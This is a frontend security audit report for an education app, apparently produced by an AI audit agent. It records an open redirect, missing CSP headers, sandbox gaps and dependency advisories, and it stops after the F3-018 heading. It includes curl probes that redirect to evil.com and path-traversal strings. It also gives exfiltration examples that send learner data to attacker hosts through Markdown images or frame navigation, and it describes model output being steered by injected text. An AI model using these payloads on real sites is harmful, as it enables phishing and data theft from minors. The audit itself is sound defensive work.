# F3 — Frontend security (whole frontend)

## 1. Header

- Stage: F3 frontend security (single run over `frontend/`, plus `sandbox/src` where it runs in the learner's browser)
- Agent: audit agent (general-purpose), model claude-sonnet-5-5, effort high
- Baseline: tag `audit-baseline-2026-11-21`, SHA `c56dc680c3c238d948894a63bb2b21cc09182bcb` (working tree = tag; checked with `git diff --stat`)
- Date: 2026-11-23
- Mode: mock/local only. No Docker, no browser. A Next dev server on `127.0.0.1:13931` in a throwaway worktree (`../socra-proof-F3`, removed at the end) against a tiny fake backend on `127.0.0.1:18931` (`F3/fake_backend.py`, echoes the path and headers it receives). The worktree has no `.env`, so nothing was loaded from the real one. Telemetry off. No LLM or tracing setting was touched. Nothing left this machine except `bun audit` (package names and versions to the npm registry) and web searches for advisories (no project data).
- Live tokens and spend: none.
- Scratch and proofs: `docs/audit/2026-11-21/F3/` (`xss-payloads.test.tsx`, `xss-payloads.out.txt`, `bun-audit*.txt/json`, `fake_backend.py`).
- Limit of the proof: because no browser may be started in this stage, "executes" for XSS was decided from the DOM the real component renders (an HTML parser walks the output for scripts, `on*` handlers, `javascript:`/`data:` URLs, `<iframe>`, `<svg>`, `<style>`). Findings that need a real browser to confirm are marked Likely and handed to B3g.

## 2. Summary

- **No script execution was found.** 34 hostile payloads (raw HTML, `javascript:`/`data:`/`vbscript:` links and images in every Markdown form, KaTeX `\href`, `\url`, `\includegraphics`, `\html*`, `\text{<script>}`) went through the real `Markdown` component: all inert. react-markdown is used without `rehype-raw`, with its default URL filter, and KaTeX runs with `trust` off. The only `dangerouslySetInnerHTML` sinks are KaTeX output (`trust:false`), highlight.js output (escaped) and a chart `<style>` built from a closed set of four keys.
- **The sandbox iframe is built the right way** (`sandbox="allow-scripts"`, no `allow-same-origin`, opaque origin, messages accepted only from the iframe's own window, parsed to fixed shapes). Its containment is weaker than the docs and the Privacy page say (F3-004), and there is no app-wide CSP at all (F3-002).
- **Auth in Next is cosmetic by design** (`proxy.ts` checks only that a marker cookie exists; the API authorises). There are no server actions, and the only route handlers are the `/api` proxy and `/api/session`. I tried path traversal through the proxy (`..`, `%2e%2e`, `%2f`, `%5c`, double encoding): no way out of `/api/`.
- **Open redirect confirmed on a live server** (B2d-001): a signed-in visitor of `/auth?next=/.//evil.com` gets `307 Location: http://evil.com/`. I set the severity: **Medium** (F3-001).
- **Biggest gaps:** no CSP, no clickjacking protection or any other security header (F3-002); model Markdown may load remote images and link anywhere (F3-003); Next.js 16.3.6 is behind a long advisory list, none reachable by this app's features (F3-005); the proxy buffers unlimited request bodies (F3-006); the only frontend image runs `next dev` (F3-007).
- Cookies are httpOnly and SameSite=Lax; tokens never reach JavaScript; the CSRF header flow is correct; payment amounts always come from the server; no analytics, no third-party fonts at run time; `NEXT_PUBLIC_*` is two URLs.

**Counts:** Critical 0 · High 0 · Medium 7 · Low 6 · Info 5 (18 findings).

**Critical/High IDs:** none.

## 3. Findings

### F3-001 — Open redirect: `next=/.//evil.com` passes `safeNext` and the signed-in route guard redirects off-site
- Severity: Medium (final severity for B2d-001)
- Confidence: Confirmed (server half reproduced on a live Next server; the client half is Likely, no browser)
- Category: security
- Where: `frontend/lib/safe-redirect.ts:13-22` (`RedirectPolicy.safeNext`), `frontend/lib/route-guard.ts:18-20,42-44`, `frontend/proxy.ts:14` (`NextResponse.redirect(new URL(target, request.url))`), `frontend/lib/auth-form.ts` (`AuthRules.destination` returns `next` raw), `router.push(next)` in `app/auth/auth-form.tsx:80`, `app/auth/verify/verify-form.tsx:68`, `app/auth/reset/reset-form.tsx:70`, `app/auth/finish/finish-form.tsx:66`, `app/onboarding/onboarding-view.tsx:156`
- Evidence: `safeNext` resolves the value against a placeholder origin and returns the resolved *path*; dot-segments make that path start with `//`.
  ```
  $ curl -s -D - -o /dev/null -H 'Cookie: lc_session=1; lc_onboarded=1' -G --data-urlencode 'next=/.//evil.com' http://127.0.0.1:13931/auth
  HTTP/1.1 307 Temporary Redirect
  location: http://evil.com/
  ```
  Same result for `/a/..//evil.com` and `/..//evil.com`. `//evil.com` and `/\evil.com` are correctly refused (`location: /lessons`); `/%2f/evil.com` stays on the site. A signed-out visitor is sent to `/auth?next=<encoded>` as expected.
- Impact: a link `https://<site>/auth?next=/.//evil.com` sends any already-signed-in visitor to the attacker's page straight from the server, with no click on the form, from the product's own domain. After a normal sign-in the same value reaches `router.push("//evil.com")` (Likely: Next's router does a hard navigation for a different origin; not run in a browser). Audience includes minors, and a "your session expired, sign in again" page on evil.com is the obvious use. It cannot steal the httpOnly cookies, so it is not High; it is a phishing amplifier, hence Medium. The marker cookie is only checked for presence, so the guard side needs nothing but the victim's own `lc_session`.
- Recommended fix: in `RedirectPolicy.safeNext` (and the backend twin `backend/accounts/redirect.py`) return the fallback when the resolved path starts with `//` or contains a backslash, or rebuild it as `"/" + path.replace(/^\/+/, "")`. In `RouteGuard.arrival`/`redirectFor`, build the redirect with `new URL(target, request.url)` and then refuse it when `url.origin !== request.nextUrl.origin`. Tests: add `/.//evil.com`, `/a/..//evil.com`, `/..//evil.com`, `/././/evil.com` to `lib/safe-redirect.test.ts`, one `RouteGuard.redirectFor` case, and a `proxy.ts` level test that the `Location` stays on the origin. Fail-without: remove the check and the cases fail.
- Fix size: S
- Related: B2d-001 (backend half); SP 5.2

### F3-002 — No Content-Security-Policy, no clickjacking protection and no other security header on the app
- Severity: Medium
- Confidence: Confirmed on the dev server (`next.config.ts` sets nothing, so a production build adds none); Likely for production
- Category: security / deploy
- Where: `frontend/next.config.ts` (empty config, no `headers()`), `frontend/proxy.ts` (does not set headers); no nginx or other config in the repo. Docs say so: `docs/archive/signin-implementation-plan.md` U10 ("the app sets no Content-Security-Policy today") and P14(h).
- Evidence:
  ```
  $ curl -s -D - -o /dev/null http://127.0.0.1:13931/
  HTTP/1.1 200 OK ... X-Powered-By: Next.js ...
  (no Content-Security-Policy, X-Frame-Options, frame-ancestors, X-Content-Type-Options,
   Referrer-Policy, Permissions-Policy or Strict-Transport-Security)
  ```
- Impact: (1) The app can be framed by any site, so clickjacking works on `/buy`, `/wallet`, `/profile` and the staff console. Django's `X-Frame-Options` only covers the API responses it serves. (2) Every XSS sink that may appear later (model text, a dependency bug) has no second line of defence: any inline script, any remote image/script, any form target is allowed. Today's sinks are clean (see What's good), so this is hardening, but the product renders model output to minors and takes payments. (3) No `nosniff`, `Referrer-Policy` or `Permissions-Policy` (camera, microphone, geolocation, payment off by default for the page), and `X-Powered-By: Next.js` tells scanners the stack.
- Recommended fix: add `headers()` in `next.config.ts` (or a nonce policy from `proxy.ts`) with, at least: `Content-Security-Policy` (start as `Content-Security-Policy-Report-Only`, then enforce) `default-src 'self'; script-src 'self' 'unsafe-inline' https://challenges.cloudflare.com https://checkout.razorpay.com; frame-src https://challenges.cloudflare.com https://api.razorpay.com; connect-src 'self'; img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; font-src 'self'; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'`; `X-Content-Type-Options: nosniff`; `Referrer-Policy: strict-origin-when-cross-origin`; `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(self)`; HSTS at the edge (D1); `poweredByHeader: false`. **Trap to design around:** the lesson iframe is a `srcDoc` document, and an `about:srcdoc` document inherits its parent's CSP in addition to its own `<meta>` CSP. A strict parent `script-src` without `'unsafe-eval'` would then break every lesson (`new Function` in the runtime), and adding `'unsafe-eval'` to the whole app is the wrong fix. Serve the harness from a URL of its own (`<iframe sandbox="allow-scripts" src="/sandbox/harness.html">`, still an opaque origin) with its CSP as an HTTP response header from a `headers()` rule for `/sandbox/:path*`; this also removes the string replacement of `__ASSETS__` placeholders and allows `frame-ancestors 'self'` on it. Tests: a bun test that imports the config's `headers()` and checks the set; one e2e that a lesson still renders under the policy (B3g/X2 owns the browser).
- Fix size: M
- Related: F3-004, F3-007; D1 (HSTS and the same headers at nginx)

### F3-003 — Model-written Markdown can load remote images and link anywhere (tracking and exfiltration channel)
- Severity: Medium
- Confidence: Confirmed (component output); the data path from a prompt to the output is Likely
- Category: security / privacy
- Where: `frontend/components/markdown.tsx:11-26` (`Markdown`), used for question text, model answers, sheet content, cheat sheets and quiz results (`components/lessons/*-view.tsx`, `attempt-runner.tsx`, `result-parts.tsx`, `quizzes/calibration-runner.tsx`)
- Evidence: the real component, `F3/xss-payloads.test.tsx` (`bun test`, 2 pass):
  ```
  ![x](https://evil.example/track.png)  ->  <link rel="preload" as="image" href="https://evil.example/track.png"/>
                                            <p><img src="https://evil.example/track.png" alt="x"/></p>
  [x](https://evil.example/phish)       ->  <p><a href="https://evil.example/phish">x</a></p>
  ```
  `javascript:`, `data:` and `vbscript:` URLs are removed (`<a href="">`, image without `src`), raw HTML is shown as text.
- Impact: the model sees the learner's topic, notes, profile and answers, and it can be steered by text it reads (the learner's own notes; grounding text; any future shared content). A model line such as `![](https://attacker/p.png?q=<profile summary>)` makes the learner's browser send that data and the learner's IP address to a third party without any click, and React 19 even hoists a preload `<link>` to the document head. Plain links open in the same tab with no `rel`. The reach today is small (a learner mostly injects into their own lesson), but this is data about minors leaving to an arbitrary host, and no CSP (F3-002) would stop it. The lesson iframe's own Markdown is already protected by its CSP (`img-src` is the app origin), which makes lessons break instead (B1j-008).
- Recommended fix: in `Markdown` pass `components={{ img: () => null, a: SafeLink }}` (or `disallowedElements={["img"]}`), where `SafeLink` keeps only `https:` and `mailto:` and sets `rel="noopener noreferrer nofollow"` and `target="_blank"`; allow images only from the app's own `/api/media/` path if the product wants them here. Add the CSP `img-src 'self' data: blob:` from F3-002. Tests: add the payload file `F3/xss-payloads.test.tsx` (it already asserts the current output; flip the two assertions) to `frontend/components/markdown.test.tsx`; fail-without = restore the default components.
- Fix size: S
- Related: B1j-008 (the same Markdown input breaking the lesson build); F3-002

### F3-004 — The lesson sandbox is weaker than the docs and the Privacy page claim ("cannot reach the internet")
- Severity: Medium
- Confidence: Likely (read from the harness, runtime and bridge; B3g is to prove it with a browser)
- Category: security
- Where: `sandbox/src/harness.html` and `frontend/public/sandbox/harness.html:7` (CSP), `frontend/components/lessons/lesson-sandbox.tsx:96-104`, `sandbox/src/runtime.tsx:62-72` (message listener), `frontend/content/legal/privacy.md` section 8 ("a sandbox that cannot reach the internet or your account"), `docs/reference/frontend.md:232`
- Evidence: the iframe is `sandbox="allow-scripts"` (no `allow-same-origin`, no `allow-popups`, no `allow-top-navigation`). The CSP is `default-src 'none'; script-src __ASSETS__ 'unsafe-eval'; style-src __ASSETS__ 'unsafe-inline'; font-src data:; img-src __MEDIA__ data:; connect-src 'none'; frame-src 'none'; form-action 'none'; base-uri 'none'`, delivered by `<meta>`. What it does not cover:
  1. **Navigation.** `location.href = "https://evil/?" + data` or an `<a href>` the generated code renders moves the frame itself to any site (CSP has no working `navigate-to`). The page then shows a third-party page inside the Socra lesson frame (phishing) and the request carries the lesson data in its URL.
  2. **Non-CSP channels.** `<link rel=dns-prefetch>`/`preconnect` hints and WebRTC are not governed by `connect-src`. B1j-001/002 note the same for the render check.
  3. **`script-src` and `img-src` are the whole app origin**, not the two files (`/sandbox/runtime.js`, `/sandbox/tailwind.js`). Generated code can import any same-origin script (for example Next chunks) and fetch any same-origin image URL (GET only, no cookies reach an opaque origin under SameSite=Lax).
  4. **The runtime obeys any window.** `window.addEventListener("message", ...)` in `runtime.tsx` has no `event.source` check. A site that frames the app (possible today, F3-002) can reach the nested frame through `frames[0].frames[0]` and post its own `render` message: code then runs inside the sandbox, so it is contained, but the Socra UI shows attacker content.
  5. The generated code can post forged `error` messages (the app answers by calling `POST /lessons/{id}/repair`, limited to `max_auto_runtime_repairs`, default 2 per lesson) and an unbounded `height` (a very tall frame). Both are contained and low.
  What holds: the iframe has no cookies, no storage and no parent access, and the parent accepts only parsed, fixed-shape messages from its own iframe window (`SandboxMessages.from`, unit-tested).
- Impact: the sandbox stops code from reading the learner's session or calling the API as the learner, which was the main risk. It does not stop code from sending the lesson's own data (topic, answers inside the widget) to a third party or from showing a phishing page in the frame. The code comes only from the model, steered mostly by the learner's own input, so the likelihood is low and the reach is the one lesson; but the Privacy page and the docs promise "cannot reach the internet".
- Recommended fix: (a) change the claim in `privacy.md` and `frontend.md` to what is true until fixed; (b) in `runtime.tsx` refuse any `message` whose `event.source !== window.parent`; (c) detect frame navigation (the iframe `load` event firing a second time, or a `beforeunload` guard in the runtime) and reload the harness; (d) narrow `script-src`/`img-src` to `/sandbox/runtime.js` and `/sandbox/tailwind.js` and to `/api/media/`; (e) serve the harness from its own URL with the CSP as a header (see F3-002); (f) clamp `height` to a maximum in `LessonSandbox`. Tests: bun tests for (b) and (f) in `lib/sandbox-bridge.test.ts`; B3g's browser run decides items 1, 2 and 4.
- Fix size: M
- Related: B1j-001, B1j-002, B3g; LS-06; F3-002

### F3-005 — Next.js 16.3.6 is behind a long list of advisories (none reachable by this app's features), and the CLI `shadcn` sits in `dependencies`
- Severity: Medium
- Confidence: Confirmed for the version and the advisory list; reachability analysed from code and config
- Category: security / dependencies
- Where: `frontend/package.json` (`"next": "16.3.6"`, `"react": "19.2.8"`, `"shadcn": "^4.21.0"` under `dependencies`), `frontend/bun.lock`; `sandbox/package.json`
- Evidence: `bun audit` (outputs in `F3/bun-audit-full.txt` and `F3/bun-audit.json`; `bun audit` 1.3.2 has no `--prod` flag, so one run covers all): **51 advisories, 2 critical, 13 high, 30 moderate, 6 low.** By package: `next` 16 (2 critical, 2 high, 11 moderate, 1 low); `katex` 1 low; the rest come through `shadcn` (`@modelcontextprotocol/sdk`, `hono`, `@hono/node-server`, `body-parser`, `qs`, `zod`, `ip-address`, `fast-uri`, `undici`, `systeminformation`), `eslint`/`eslint-config-next` (`minimatch`, `zod`) and `postcss` (`source-map-js`, build time). The `sandbox/` package has 1 (katex, low). Next advisories, with whether this app can reach each:
  | Advisory | Affected / fixed | Reachable here? |
  |---|---|---|
  | GHSA-2464-fhr4-w9xw (CVE-2026-96889) unauthenticated RCE through image optimisation of SVG files, critical | 16.0.0-16.4.0 / 16.4.1; needs `sharp` < 0.35.5 and `dangerouslyAllowSVG` | No: `bun.lock` has sharp 0.35.5, `next.config.ts` is empty, no `next/image`, no SVG in `public/` |
  | GHSA-673q-mjm6-r5xr unauthenticated RCE in `use cache` functions returning typed arrays, critical | 16.0.0-16.4.0 / 16.4.1; needs Cache Components | No: no `use cache`, `cacheComponents` unset |
  | GHSA-p3m5-59mp-jv5r DoS via Server Actions, high | 16.0.0-16.4.0 / 16.4.1 | No: no `"use server"` in the code |
  | GHSA-cjq9-62q9-8jv4 SSRF in image optimisation, high | 16.0.0-16.3.7 / 16.3.8 | No: no `images.remotePatterns` |
  | SVG rejection bypass, cache leaks across root params, `use cache` binary keys, shared shell cache poisoning (Cache Components), Edge `x-middleware-set-cookie` | up to 16.4.4 / 16.4.5 | No: no Cache Components, no Edge routes |
  | Cross-client response injection through stale compressed response framing (GHSA-pc58-hwjq-p385) | up to 16.4.4 / 16.4.5 | Unlikely: `app/api/[...path]/route.ts` returns a fetched `Response`, but it deletes `content-encoding` and `content-length` and the upstream is Django, not attacker-controlled |
  | SSG/ISR cache poisoning (CVE-2026-94543) | Pages Router only | No: App Router only |
  | `/_next/image` endpoint | enabled by default in `next start` | Present but serves only local `public/` files |
  Sources: [Next.js November 2026 security release](https://nextjs.org/blog/november-2026-security-release), [The Hacker News on the October out-of-band patch](https://thehackernews.com/2026/10/nextjs-ships-out-of-band-patch-for-two.html), [GHSA-2464-fhr4-w9xw](https://github.com/advisories/GHSA-2464-fhr4-w9xw) (read through a search), [September 2026 release](https://nextjs.org/blog/september-2026-security-release). I could not open the GitHub pages for GHSA-673q and GHSA-cjq9; their scope comes from the Hacker News and Next.js pages. The patched line is **16.4.5** (Active LTS). React 19.2.8: the advisories name the `react-server-dom-*` packages, which Next vendors, so the Next upgrade is what fixes them.
  The old CVE class "middleware bypass by header" (CVE-2025-29927, `x-middleware-subrequest`) is fixed in this version; the proxy forwards that header to Django unchanged (harmless there, see F3-014).
- Impact: none of the criticals is reachable today. The risk is that one small change (a `next/image` for a logo, `use cache` for a page, an upload) turns an unreachable Critical into a reachable one, and that a scanner on the launch domain sees a known-vulnerable version. `shadcn` is a CLI but is installed with the app, so its tree (MCP SDK, express, hono, undici) is in the image and in every audit.
- Recommended fix: `bun add next@16.4.5` (and `eslint-config-next@16.4.5`, `@next/env@16.4.5`), rebuild, run `make check`. Move `shadcn` to `devDependencies` (or run it with `bunx`). Add `images: { unoptimized: true }` to `next.config.ts` until images are used, which turns off the optimiser endpoint. Add `bun audit --audit-level=high` to CI as a warning job. Update `katex` under `rehype-katex` (nested 0.16.47 is below 0.18.2; the low advisory needs an existing prototype pollution first).
- Fix size: S
- Related: F3-007; D1

### F3-006 — The `/api` proxy buffers whole request bodies in memory, with no size limit, for anyone
- Severity: Medium
- Confidence: Confirmed (60 MB upload accepted; memory measured)
- Category: security / performance (denial of service)
- Where: `frontend/app/api/[...path]/route.ts:44-52` (`body: hasBody ? await request.arrayBuffer() : undefined`)
- Evidence: the file's comment says the body is buffered on purpose. Local run: `curl -X POST --data-binary @60MB.bin http://127.0.0.1:13931/api/lessons` (no cookie, no auth) was read in full (`sent=60000000`) and the Next server's resident memory went from 492 MB to 638 MB (+145 MB, about 2.4 times the body). The route handler has no size cap and the `matcher` of `proxy.ts` does not cover `/api`.
- Impact: one unauthenticated client can use gigabytes of the frontend process's memory with a few requests (Django's own `DATA_UPLOAD_MAX_MEMORY_SIZE` is only reached after the whole body has been read and forwarded). The API is JSON, so real bodies are tiny. An nginx `client_max_body_size` in front mitigates it, but nothing in the repo sets one.
- Recommended fix: in `forward`, refuse early: `const length = Number(request.headers.get("content-length")); if (length > MAX) return Response.json({detail: "Too large", code: "payload_too_large"}, {status: 413})`, and for a body with no `content-length` read the stream with a counter that aborts at `MAX` (for example 256 KB, the largest real body is a lesson note or a code answer). Test: bun test of the handler with a fake request of `MAX + 1` bytes returning 413 without calling `fetch`. D1: also set `client_max_body_size` at nginx.
- Fix size: S
- Related: D1 list

### F3-007 — The only frontend image runs `next dev` and there is no production build or start path
- Severity: Medium
- Confidence: Confirmed (read)
- Category: deploy
- Where: `frontend/Dockerfile` ("Local development image", `CMD ["bun", "run", "dev", "--hostname", "0.0.0.0"]`), `docker-compose.yml` frontend service (mounts the source, `NODE_ENV` unset); no `output: "standalone"`, no production compose file
- Evidence: the Dockerfile copies the whole source (`COPY . .`) and starts the dev server; nothing in the repo runs `next build`/`next start`. `docs/process/testing.md` mentions production builds only for F1's performance runs. I did not run a production build here (memory), so what a build emits is read from config: `next.config.ts` sets no `productionBrowserSourceMaps` (default off), no `images`, no `headers`.
- Impact: deploying this image as it is would serve the dev server: development error overlays and stack traces, un-minified code with source maps, the HMR WebSocket, much higher memory and slower pages, and Next's dev-only endpoints; `next dev` has had cross-origin dev-server advisories of its own (one is in the audit list: "information disclosure in development server's Model Context Protocol endpoint"). It also means no one has yet checked a production build for secrets, source maps or console output.
- Recommended fix: add a multi-stage production Dockerfile (`next build` then `next start`, or `output: "standalone"`), run as a non-root user, with `NODE_ENV=production`, no source mounted, and the build-time `NEXT_PUBLIC_*` values passed as build args; run the grep for secrets over `.next/static` as a CI step. Keep the dev image for `make up`. Test: a CI job that builds it and curls `/` and `/api/session`.
- Fix size: M
- Related: F3-002, F3-005; D1 (this is for D1/B4 to own)

### F3-008 — The landing page takes the first `X-Forwarded-For` entry, which the visitor chooses
- Severity: Low
- Confidence: Likely (read; the proxy half was fixed, this one was not)
- Category: security
- Where: `frontend/app/page.tsx:35` (`headers().get("x-forwarded-for")?.split(",")[0]`) and `frontend/lib/landing/public-landing.ts` (forwards it to Django as `x-forwarded-for`)
- Evidence: `app/api/[...path]/route.ts` and `ClientAddress` deliberately use the entry added by *our* proxy (last, or N from the right) because "taking the first entry let the client pick the address every limit counts". The landing page does the opposite for its two server-side reads.
- Impact: a client can pick the address the public endpoints' limits count (to dodge them, or to burn someone else's bucket so that visitor's landing page loses its prices and testimonials). The endpoints are public and cheap, hence Low.
- Recommended fix: `ClientAddress.of(headers().get("x-forwarded-for"), ClientAddress.hops(process.env.EDGE_PROXY_HOPS))` in `app/page.tsx`. Test: extend `lib/client-address.test.ts`.
- Fix size: S
- Related: B2d-004 (garbage `X-Forwarded-For` answers 500), `docs/reference/api.md`

### F3-009 — Payment redirect and Razorpay options trust the server's values without checking them
- Severity: Low
- Confidence: Likely (read)
- Category: security (defence in depth)
- Where: `frontend/lib/payments/checkout-adapters.ts:9-14` (`RedirectCheckout`: `window.location.assign(checkout.redirect_url)`), `frontend/lib/payments/razorpay-checkout.ts:46-60` (`...checkout.client` spread into the Razorpay options)
- Evidence: any string the API returns is assigned to `location` (a `javascript:` URL would run; an `https://evil` URL would be followed). The `client` object is spread first and then `handler`/`modal` are overwritten, but keys such as `callback_url`, `redirect`, `key`, `order_id` and `amount` come straight from the server.
- Impact: the server creates the order and is trusted, so this is only exploitable if the API is compromised or a bug lets a user influence `redirect_url`. It is cheap to make the browser refuse a bad value. The amount shown anywhere in the UI comes from the server's order (`amount_paise`); the browser sends no amount (`BuyRequest` has only `plan`, `quantity`, `credits`, `gateway`), which is correct.
- Recommended fix: `RedirectCheckout.begin` accepts only `https:` URLs whose host is on a short allow-list (`checkout.stripe.com`, `*.razorpay.com`, plus the app's own origin for the fake gateway in development); `RazorpayCheckout` picks the keys it needs (`key`, `order_id`, `amount`, `currency`, `name`, `prefill`, `retry`) instead of spreading. Tests in `lib/payments/checkout-adapters.test.ts`.
- Fix size: S
- Related: B1b, B2b

### F3-010 — Privacy page and cookie table do not match what the browser loads and sets
- Severity: Low
- Confidence: Confirmed (read)
- Category: privacy
- Where: `frontend/content/legal/privacy.md:35-45` (cookie table), section 4 (third parties); `frontend/lib/captcha.ts:50` (Turnstile script), `frontend/lib/setup-marker.ts` (`lc_setting_up`)
- Evidence: (1) when the sign-up check is on, `/auth`, `/auth/verify`, `/auth/forgot` and `/auth/finish` load `https://challenges.cloudflare.com/turnstile/v0/api.js`, which sends the visitor's IP address and browser signals to Cloudflare before any account exists. The Privacy page never names Cloudflare or Turnstile. (2) The cookie table lists `lc_access`, `lc_refresh`, `lc_session`, `lc_onboarded`, `csrftoken` only; the app also sets `lc_signup`, `lc_oauth`, `lc_finish` (httpOnly, short) and `lc_setting_up` (JavaScript-set, SameSite=Lax, no `Secure` flag). (3) The table says the sign-in cookies are "secure"; that is true only when `AUTH_COOKIE_SECURE=true` is set, and its default is `False` (`backend/config/settings.py:384`). Nothing at start-up checks it (see For D1). (4) `sessionStorage` holds the sign-up email address and the typed topic (`lib/pending-email.ts`, `lib/pending-topic.ts`); the table's "browser storage" line covers it only loosely.
- Impact: the check is off at launch (`signin plan`, 12.7), so (1) becomes real only when someone turns it on; (2) and (3) are wording and configuration gaps in a page meant for learners and parents.
- Recommended fix: add Cloudflare Turnstile to section 4 and to the console's switch description ("name it before you turn it on"), list every cookie, and add a `check --deploy` rule that fails when `AUTH_COOKIE_SECURE` is false and `DJANGO_DEBUG` is false. Turnstile and Razorpay scripts cannot carry SRI (the providers change them in place), which is the usual accepted risk; mitigate with the CSP of F3-002.
- Fix size: S
- Related: F3-002; D1; privacy decisions in the product brief

### F3-011 — A page-level proxy (`proxy.ts`) and the console gate decide by cookie presence or client state only
- Severity: Low
- Confidence: Confirmed (read, and probed)
- Category: design
- Where: `frontend/proxy.ts`, `frontend/lib/route-guard.ts`, `frontend/lib/session-probe.ts`, `frontend/components/console/console-shell.tsx`, `frontend/lib/console-gate.ts`
- Evidence: `RouteGuard` checks `request.cookies.has("lc_session")`; `curl -H 'Cookie: lc_session=1; lc_onboarded=1' /lessons` serves the page shell to anyone. The console shell is a client component that waits for `/auth/me` and shows the not-found page to non-staff, but the console's JavaScript chunks are served to everyone. This is documented ("the API still authorises every request") and the tested endpoints answer non-staff with 404 (B3 reports).
- Impact: none by itself: no data is in the shells. What an attacker learns is the console's screens, routes, field names and the API paths it calls (the chunks are public). Do not rely on `lc_onboarded`/`lc_setting_up` for anything but navigation.
- Recommended fix: none required. Keep a rule that no page may render server-side data from a cookie marker alone; if the console is ever moved to server components, check `is_staff` on the server there. Optionally serve the console from a separate build or path guarded at the edge (D1) so its code is not public.
- Fix size: S
- Related: B3 slices on console endpoints

### F3-012 — Nested `katex` 0.16.47 under `rehype-katex` is below the fixed version of a trust-bypass advisory
- Severity: Low
- Confidence: Confirmed (lockfile), exploitability Suspected
- Category: dependencies
- Where: `frontend/bun.lock` lines for `rehype-katex/katex` and `micromark-extension-math/katex` (0.16.47); direct `katex` is 0.19.1; same in `sandbox/bun.lock` (`mafs/katex`, `rehype-katex/katex`)
- Evidence: `bun audit` in `frontend/` and `sandbox/` reports "KaTeX: Existing prototype pollution can bypass trust restrictions" for `>=0.11.0 <0.18.2`. The rendering of model Markdown uses `rehype-katex`, which brings its own 0.16.47. It needs a prototype pollution first, and all the payloads in `F3/xss-payloads.test.tsx` (including `\href`, `\url`, `\htmlClass`, `\htmlStyle`) were inert.
- Impact: low; it is one more reason to keep the pollution surface empty and to add the CSP.
- Recommended fix: `bun update rehype-katex` or a `overrides` entry (`"katex": "0.19.1"`) in both `package.json` files, re-run the payload test.
- Fix size: S
- Related: F3-005

### F3-013 — `lc_setting_up` is written from JavaScript with no `Secure` flag and no expiry
- Severity: Low
- Confidence: Confirmed (read)
- Category: security / hygiene
- Where: `frontend/lib/setup-marker.ts:11-14`
- Evidence: `document.cookie = "lc_setting_up=1; path=/; SameSite=Lax"` (session cookie, over http as well as https).
- Impact: none beyond navigation (the guard only lets a refresh stay on the last onboarding step), but it is the one cookie of the app that the server does not set with the standard flags.
- Recommended fix: add `; Secure` when `location.protocol === "https:"` and `; max-age=3600`. Test in `lib/setup-marker.test.ts`.
- Fix size: S
- Related: F3-010

### F3-014 — Proxy forwards every request header to Django, including internal Next headers
- Severity: Info
- Confidence: Confirmed
- Category: design
- Where: `frontend/app/api/[...path]/route.ts:36-41`
- Evidence: from the local run, with these request headers set by the client: `Authorization: Bearer t`, `X-Middleware-Subrequest: middleware`, `Cookie: lc_session=1; sessionid=x`; Django's stand-in received all three, together with `x-forwarded-for` (corrected to the client's entry), `x-forwarded-host`, `x-forwarded-proto`. `host` and `content-length` are removed.
- Impact: Django ignores `Authorization` (cookie JWT only) and `x-middleware-subrequest`; the proxy is correct to forward the cookies. Stripping Next-internal prefixes keeps a future Django feature from trusting them.
- Recommended fix: add `x-middleware-*`, `x-nextjs-*`, `x-invoke-*` and `authorization` to `REQUEST_SKIP`.
- Fix size: S
- Related: F3-005

### F3-015 — The proxy holds up under path-traversal and SSRF probes (nothing to fix)
- Severity: Info
- Confidence: Confirmed
- Category: security
- Where: `frontend/app/api/[...path]/route.ts`
- Evidence: against the stand-in backend: `/api/%2e%2e/admin/` and `/api/.%2e/admin/` are normalised by Next itself to `/admin` (a Next 308, never forwarded); `/api/..%2fadmin`, `/api/%2e%2e%5cadmin`, `/api/x%2f..%2f..%2fadmin`, `/api/%252e%252e/admin` reach the backend as `/api/..%2Fadmin`, `/api/..%5Cadmin`, `/api/x%2F..%2F..%2Fadmin` and `/api/%252e%252e/admin`, all still under `/api/` (the backend resolver does not normalise them). The target origin is fixed by `DJANGO_API_ORIGIN`; the path is built with `encodeURIComponent` per segment, `redirect: "manual"` stops redirect following, and the host header is not forwarded. No SSRF.
- Impact: none. Recorded so a change to the proxy re-runs these probes.
- Recommended fix: add the five paths to a bun test of the handler (target URL stays under `/api/`).
- Fix size: S
- Related: —

### F3-016 — Information the client bundle and the browser expose (checked, acceptable)
- Severity: Info
- Confidence: Confirmed
- Category: security
- Where: `frontend/next.config.ts`, `app/error.tsx`, `app/global-error.tsx`, `app/console/(shell)/error.tsx`
- Evidence: `NEXT_PUBLIC_BACKEND_URL` and `NEXT_PUBLIC_DJANGO_ADMIN_URL` are the only public variables (two URLs, no secrets); the console links to the Django admin only when the value is `http(s)`. `console.error(error)` appears in the three error boundaries only; no `console.log`. No `TODO`/key text was found by grep in `app/components/lib`. No analytics, tag manager, pixel or third-party font at run time (`next/font/google` downloads at build and self-hosts). Source maps: not enabled by config (cannot be confirmed without a production build, F3-007).
- Impact: the admin URL and the backend origin are visible to anyone, which is normal (`/admin` must be closed at the edge: D1).
- Recommended fix: none. When the production build exists, grep `.next/static` for the secret names from `.env.example`.
- Fix size: S
- Related: F3-007

### F3-017 — Cookie, CSRF and CORS design (checked, nothing to fix in the frontend)
- Severity: Info
- Confidence: Confirmed (read frontend and `backend/accounts/cookies.py`, `authentication.py`)
- Category: security
- Where: `frontend/lib/api.ts`; `backend/accounts/cookies.py:88-100`; `backend/config/settings.py:30-36,384-386`
- Evidence: `lc_access`, `lc_refresh` (path `/api/auth`), `lc_session`, `lc_onboarded`, `lc_signup`, `lc_oauth`, `lc_finish` are `HttpOnly`, `SameSite=Lax`, `Secure` by setting. The browser reads only `csrftoken` (Django default, readable by design) and sends it as `X-CSRFToken` on every POST, PUT, PATCH and DELETE; `lc_access` auth enforces Django's CSRF check (`CookieJWTAuthentication.enforce_csrf`). Nothing is kept in `localStorage` that is an identity or a token (`lesson-book`, `notice-dismissals` hold page-read and dismissal state; `sessionStorage` holds the in-progress setup, deck place, sign-up email and topic). There is no CORS configuration: the browser only talks to its own origin through the proxy. The one 401 path silently refreshes once and retries; auth endpoints are excluded from the retry.
- Impact: none. Production needs `AUTH_COOKIE_SECURE=true` and `DJANGO_CSRF_TRUSTED_ORIGINS` set to the public origin (the default allows only localhost, so every unsafe request would be refused 403 on another host): see For D1.
- Recommended fix: none in the frontend.
- Fix size: S
- Related: F3-010; D1

### F3-018 — Giphy, Wikimedia and Openverse images never reach the browser directly (checked)
- Severity: Info
